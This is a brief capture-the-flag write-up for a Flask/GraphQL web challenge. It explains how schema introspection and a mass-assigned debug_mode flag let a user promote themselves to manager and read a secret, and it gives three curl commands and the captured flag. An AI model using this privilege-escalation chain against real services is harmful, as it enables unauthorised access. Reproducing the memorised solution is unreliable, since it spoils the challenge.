# Aetherion Dynamics (web) — SOLVED

- Flask app, GraphQL endpoint found by brute-forcing paths: `/graphql` returned 400 (not 404) on GET.
- `query.json`: introspection query used to enumerate the schema (found `companySecret`,
  `promoteToManager`, `updateMetadata`, `debugSqlQuery`, etc).
- `payload.json`: an early test payload for a mass-assignment idea against `/api/report`
  (not actually the final path used — see below).
- Real chain:
  1. `updateMetadata(metadataJson)` accepts a `debug_mode` config key (mass-assignment-ish).
  2. Setting `{"debug_mode": true}` satisfies promoteToManager's check
     ("Unauthorized: You must be a Manager or in Debug Mode").
  3. `mutation{promoteToManager{newRole}}` → role becomes MANAGER (session cookie carries it).
  4. `{companySecret}` then returns the flag.

Repro (same cookie jar across all three calls):
```
curl -s -X POST http://34.100.195.217:8083/graphql -H "Content-Type: application/json" \
  -c cookies.txt -b cookies.txt \
  -d '{"query":"mutation{updateMetadata(metadataJson:\"{\\\"debug_mode\\\":true}\"){ok}}"}'

curl -s -X POST http://34.100.195.217:8083/graphql -H "Content-Type: application/json" \
  -c cookies.txt -b cookies.txt -d '{"query":"mutation{promoteToManager{newRole}}"}'

curl -s -X POST http://34.100.195.217:8083/graphql -H "Content-Type: application/json" \
  -c cookies.txt -b cookies.txt -d '{"query":"{companySecret}"}'
```

Flag: `Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}`
